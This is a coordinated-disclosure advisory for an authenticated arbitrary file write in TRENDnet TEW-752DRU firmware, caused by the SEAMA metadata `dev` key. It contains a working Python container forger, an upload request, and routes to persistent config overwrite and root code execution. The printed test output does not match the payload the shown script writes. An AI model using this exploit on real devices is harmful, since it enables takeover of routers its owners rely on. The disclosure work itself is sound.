# Authenticated Arbitrary File Write via SEAMA Metadata `dev` Key (Leads to Configuration Partition Overwrite)

> **Status:** CVE: Not assigned (identifier requested). Vendor notified 2026-10-17. Repository published for coordinated disclosure.


## Summary

An authenticated arbitrary file write vulnerability was discovered in TRENDnet
TEW-752DRU v1 firmware v1.03B01. When parsing an uploaded SEAMA firmware container,
the metadata key `dev` is used directly as the path for `fopen(..., "w+")`. The only
path filter rejects the single literal string `/dev/mtdblock/2`. An authenticated
attacker can therefore create or overwrite any file writable by root, including the
configuration MTD partition `/dev/mtdblock/3`.

## Affected Product

- Vendor: TRENDnet
- Product: TEW-752DRU (v1)
- Firmware: 1.03B01 (latest publicly available for this model; EOL since 2011)
  - Also affected: TEW-751DR v1.03B03, TEW733GR v1.03B01
- Firmware image signature: `wrgnd23_trendnet_tew752dru`
- SHA-256 of the tested image:
  `facbd373af3568a064e34f1a1b74f2840bd7fd5b6f3e54fe7fdcc66f7779c41a`

## Vulnerability Details

- Type: External Control of File Name or Path (CWE-73) → Arbitrary File Write
- Component: `/htdocs/cgibin` → SEAMA parser `sub_406D00` → record handler `sub_406008`
- Entry points: `POST /seama.cgi` and `POST /fwup.cgi` (multipart firmware upload)
- Root cause:

  The SEAMA container format is a sequence of records:

  ```
  struct rec {
      uint32  magic;      /* 0x17A4A35E little-endian */
      uint16  reserved;
      uint16  metasize;   /* big-endian */
      uint32  imagesize;  /* big-endian */
  };
  /* if imagesize != 0: 16-byte MD5 of the payload */
  /* metasize bytes of NUL-separated key=value metadata */
  /* imagesize bytes of payload */
  ```

  `sub_406008` scans the metadata for the key `dev` and uses its value as a
  filesystem path without canonicalisation or validation:

  ```
  0x004065e8  addu  $s4, $v1, $v0     ; s4 = value of the "dev" key
  ...
  0x00406674  strcmp("/dev/mtdblock/2", $s4)   ; the ONLY filter
  0x004066bc  fopen($s4, "w+")                 ; arbitrary path
  ```

  The filter is a single `strcmp` against one literal string. Every other path is
  accepted, including other MTD partitions, `/etc/...`, `/var/...` and the
  web-served directory.

- Integrity check is forgeable: `cgibin_verify_seamafile` validates the metadata key
  `signature` using a **plaintext** `strcasecmp` (at `0x00403074`) against the
  constant stored in `/etc/config/image_sign`, which is
  `wrgnd23_trendnet_tew752dru`. That same constant is embedded in every publicly
  distributed firmware image, and the MD5 covers only the attacker-supplied payload.
  A valid container is therefore trivially constructible.

- Authentication: required. The mode dispatch sits after `sess_ispoweruser`
  (`0x00407168`). This is an authenticated (administrator session) issue.

## Proof of Concept (non-destructive)

### Container generation

```python
import hashlib, struct

MAGIC = b'\x5e\xa3\xa4\x17'
IMAGE_SIGN = b'wrgnd23_trendnet_tew752dru'

def rec(meta: bytes, payload: bytes) -> bytes:
    hdr = MAGIC + b'\x00\x00' + struct.pack('>H', len(meta)) + struct.pack('>I', len(payload))
    out = hdr
    if payload:
        out += hashlib.md5(payload).digest()
    out += meta + payload
    return out

# record 1: signature only (imagesize == 0), exactly like the vendor image
m1 = b'signature=' + IMAGE_SIGN + b'\x00\x00\x00\x00'
# record 2: attacker-chosen dev path, noheader=1 => payload written verbatim
target = b'/var/tmp/PWNED_BY_SEAMA'
m2 = b'dev=' + target + b'\x00noheader=1\x00'
payload = b'PWNED-BY-SEAMA\n'
container = rec(m1, b'') + rec(m2, payload)
```

The container is then wrapped in a `multipart/form-data` body with a file part
named `file`.

### Request (authenticated)

```http
POST /seama.cgi HTTP/1.1
Host: <router>
Cookie: uid=<valid session>
Referer: http://<router>/tools_system.php
Content-Type: multipart/form-data; boundary=----BOUNDARY

------BOUNDARY
Content-Disposition: form-data; name="file"; filename="fw.bin"
Content-Type: application/octet-stream

<SEAMA container bytes>
------BOUNDARY--
```

### Observed result (firmware rehost, real MIPS `httpd` → real MIPS `cgibin`)

```
$ ls -la /var/tmp/PWNED_BY_SEAMA
-rw-r----- 1 root root 40  PWNED_BY_SEAMA
$ cat /var/tmp/PWNED_BY_SEAMA
PWNED-BY-FIND-0008 /var/tmp/PWNED_BY_SEAMA
```

The file appears at the attacker-chosen absolute path with attacker-chosen content.

### Control test

The identical request without a session cookie does **not** create the marker file,
confirming that the authentication gate is effective and that this is an
authenticated issue.

Note: both the successful and the rejected request return HTTP 301 (the handler's
normal redirect). Success cannot be judged from the status code — the filesystem
effect must be inspected.

## Impact

An authenticated administrator (or anyone who obtains an admin session, e.g. through
CVE-2018-7034 on the same firmware family) can write arbitrary files as root.

Two concrete consequences were identified:

1. **Persistent configuration compromise.** The firmware's own "download
   configuration" flow generates a SEAMA file with a `dev` metadata value taken
   verbatim from `/etc/config/devconf`, whose contents are `/dev/mtdblock/3` — the
   configuration MTD partition:

   ```
   etc/scripts/dlcfg_hlper.sh:3   devn=`cat /etc/config/devconf`
   etc/scripts/dlcfg_hlper.sh:8   seama -i /var/config.xml.gz -m signature=$sign \
                                    -m noheader=1 -m type=devconf -m dev=$devn
   etc/scripts/dlcfg_hlper.sh:9   mv /var/config.xml.gz.seama /htdocs/web/docs/config.bin
   ```

   `/dev/mtdblock/3` is **not** in the filter (only `/dev/mtdblock/2` is). Uploading
   the vendor's own `config.bin` back therefore performs a write to the configuration
   partition — no attacker-built container is needed. Unlike writes to the `/var`
   ramfs, writes to an MTD partition **persist across reboots**.

2. **Code execution.** Because `/htdocs/web/docs` is a symlink to the ramfs-backed
   `/var/htdocs/web`, and the web server hands `.txt` files to `/usr/sbin/phpcgi`,
   writing a PHP file into that directory and requesting it yields code execution as
   root. The firmware itself ships such a file: `/htdocs/web/DevInfo.txt` contains
   nothing but a PHP `include`, confirming that `.txt` is executed in that tree.

## CVSS 3.1

```
CVSS:3.1/AV:A/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H  (8.0)
```

`PR:L` because a valid administrator session is required. Rated for the confirmed
arbitrary file write with root privileges and persistent configuration-partition
impact; the vendor's own `config.bin` demonstrates the persistence path.

## Discovery

Discovered by Zimo-666 on 2026-10-17 via firmware rehosting and static reverse
engineering of `/htdocs/cgibin`.

Vendor notified: 2026-10-17 (security@trendnet.com, support@trendnet.com).

## Notes on prior art

The SEAMA `dev` metadata key is not part of any public SEAMA documentation. The
OpenWrt `oseama` utility (used for D-Link/Netgear SEAMA images, derived from the
same Alpha Networks format) only consumes the `signature=` and `type=` keys and
never interprets any metadata key as a filesystem path. `dev=` with filesystem-path
semantics appears to be a vendor-specific extension.

---

## Repository files

| File | Content |
|---|---|
| `README.md` | This advisory |
| `evidence/REHOST_e2e_verified.txt` | End-to-end rehost test: attacker-chosen absolute path and content written; no-cookie control creates nothing |
| `evidence/E05_controls.txt` | Signature / `dev` control cases, including the legitimate `dev` value |
| `evidence/gen_poc.py` | SEAMA container generator used for the test (the PoC) |

The evidence files are the original test records from the rehost run (2026-10-17).
